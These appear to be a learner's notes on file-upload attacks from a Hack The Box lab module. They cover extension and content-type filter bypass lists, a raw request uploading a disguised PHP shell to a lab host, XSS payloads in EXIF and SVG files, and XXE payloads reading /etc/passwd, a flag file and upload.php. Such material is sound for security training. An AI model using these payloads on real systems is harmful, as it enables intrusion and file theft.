Good Web Shell
https://github.com/artyuum/simple-php-web-shell/blob/master/index.php

### Client Side Verification
Client Side is user controlled so we can always change the content and other things through our request in burp.
![[Pasted image 20261201045011.png]]


#### Blacklist Filters
==🔴Extension not allowed==
For this you can do few things. 
The main cause behind is that the .php is getting filtered so you will have to fuzz for other extensions for example.
```
.asp
.aspx
.bat
.c
.cfm
.cgi
.css
.com
.dll
.exe
.hta
.htm
.html
.inc
.jhtml
.js
.jsa
.json
.jsp
.log
.mdb
.nsf
.pcap
.php
.php2
.php3
.php4
.php5
.php6
.php7
.phps
.pht
.phtml
.pl
.phar
.rb
.reg
.sh
.shtml
.sql
.swf
.txt
.xml
```
We will also un-tick the `URL Encoding` option to avoid encoding the (`.`) before the file extension. Once this is done, we can click on `Start Attack` to start fuzzing for file extensions that are not blacklisted:
![[Pasted image 20261201045945.png]]


#### Whitelist Filter
sometimes all the extensions are blocked but there are some ways around it such as 
```
Double Extension : = Where you can do like 
shell.jpg.php
```
However this does not work always because some website uses regex.
```
.jpeg.php
.jpg.php
.png.php
.php
.php3
.php4
.php5
.php7
.php8
.pht
.phar
.phpt
.pgif
.phtml
.phtm
.php%00.gif
.php\x00.gif
.php%00.png
.php\x00.png
.php%00.jpg
.php\x00.jpg
.inc
.she.php.jpg
```

#### Type Filters
Testing the file extensions are not enough. Sometimes even the other things are included to check and validate the file content such as:
1)Content-Type:- 
even if we use `shell.jpg` with a web shell content, our upload will fail
We can use:
```
https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/web-all-content-types.txt
```
To fuzz the content type which is allowed and which is not.


-> MIME TYPE
This is usually done by inspecting the first few bytes of the file's content, which contain the [File Signature](https://en.wikipedia.org/wiki/List_of_file_signatures) or [Magic Bytes](https://web.archive.org/web/20240522030920/https://opensource.apple.com/source/file/file-23/file/magic/magic.mime). For example, if a file starts with (`GIF87a` or `GIF89a`), this indicates that it is a `GIF` image, while a file starting with plaintext is usually considered a `Text` file




#### Task
![[Pasted image 20261201075120.png]]
Failed.
So first I had to access the extension which is allowed for that I will be using the above list.
![[Pasted image 20261201100727.png]]
.phtml is allowed but now It says that only images are allowed meaning our content type is getting filtered.  BUT I WAS WRONG HERE
FIRST IT IS ADVISED TO FILTER CONTENT TYPE
THEN EXTENSIONS.
![[Pasted image 20261201102534.png]]
image/gif content type allowed.
![[Pasted image 20261201103157.png]]
file extension allowed aswell...

But appearently it doesnt work because nullbyte payloads are pain in ass to work with so again.
image/gif
image/jpeg
image/jpg
image/png
They all works 
So first I will go with image/jpg and check extensions.

```
POST /upload.php HTTP/1.1
Host: 154.57.164.78:43243
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: http://154.57.164.78:43243/
X-Requested-With: XMLHttpRequest
Content-Type: multipart/form-data; boundary=----geckoformboundary30d7946c3caeb5bc4b010e7c5fd6422
Content-Length: 22532
Origin: http://154.57.164.78:43243
DNT: 1
Connection: keep-alive
Priority: u=0

------geckoformboundary30d7946c3caeb5bc4b010e7c5fd6422
Content-Disposition: form-data; name="uploadFile"; filename="shell1.gif.phar"
Content-Type: image/png

GIF8
SHELL
------geckoformboundary30d7946c3caeb5bc4b010e7c5fd6422--
```

## [Limited File Uploads](https://academy.hackthebox.com/module/136/section/1291)

---

When command execution isn’t possible due to file type restrictions (for example), we can still try to leverage vulnerable upload functionality. [Stored XSS](https://haft.fr/Offensive-Security/HTB/CPTS--and--CWES-Notes/cross-site-scripting-\(xss\)#stored-xss) can be triggered depending on the accessibility of the uploaded file in side an HTML page, as an available page itself …

One example for crafting such payloads through picture can be by exploiting meta data parameters. HTB gives the examples of `Comment` and `Artist` ones and the use of [ExifTool](https://exiftool.org/) to add such parameters to a file :

`exiftool -Comment=' "><img src=1 onerror=alert(window.origin)>' HTB.jpgexiftool HTB.jpg...SNIP...Comment                         :  "><img src=1 onerror=alert(window.origin)>`

The same principle can be applied with `.svg` files. These are particularly interesting to work with since they’re XML-based. Depending on how the server processes the picture and which measures are active, it might be possible to inject scripts into it.

_Example given for XSS embedded in `.svg` :_

`<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd"><svg xmlns="http://www.w3.org/2000/svg" version="1.1" width="1" height="1">    <rect x="1" y="1" width="1" height="1" fill="green" stroke="black" />    <script type="text/javascript">alert(window.origin);</script></svg>` 

### [XXE](https://haft.fr/Offensive-Security/websecurity-academy#xml-external-entity-xxe-injection)

Check for the associated labs on PortSwigger. This vulnerability is also elaborated in the [Web Attacks](https://haft.fr/Offensive-Security/HTB/CPTS--and--CWES-Notes/web-attacks) module yet published.

XXE on File Upload can lead to various exploitation vectors, though the most common would be to read files throughs the usual payloads :

`<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]><svg>&xxe;</svg>`

Here’s an example of `php` exploitation to retrieve content.

`<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE svg [ <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php"> ]><svg>&xxe;</svg>`

XXE can also be used to trigger SSRF like in the [following lab](https://haft.fr/Offensive-Security/Portswigger-Labs/XXE/exploiting-xxe-to-perform-ssrf-attacks). This is also covered in the later [Server-side Attacks](https://haft.fr/Offensive-Security/HTB/CPTS--and--CWES-Notes/server-side-attacks) module.

### DoS

Same then XXE, check [Web Attacks](https://haft.fr/Offensive-Security/HTB/CPTS--and--CWES-Notes/web-attacks). Note that this is rarely relevant to exploit and Proof Of Concept would require the explicit agreement of the client.


#### Task
I added into htb.svg 
```
<?xml version="1.0" encoding="UTF-8"?> <!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]> <svg>&xxe;</svg>
```
![[Pasted image 20261201234600.png]]

```
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///flag.txt">
]>
<svg>&xxe;</svg>
```
This worked


Question:- Read upload.php```
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=upload.php"> ]>
<svg>&xxe;</svg>
```
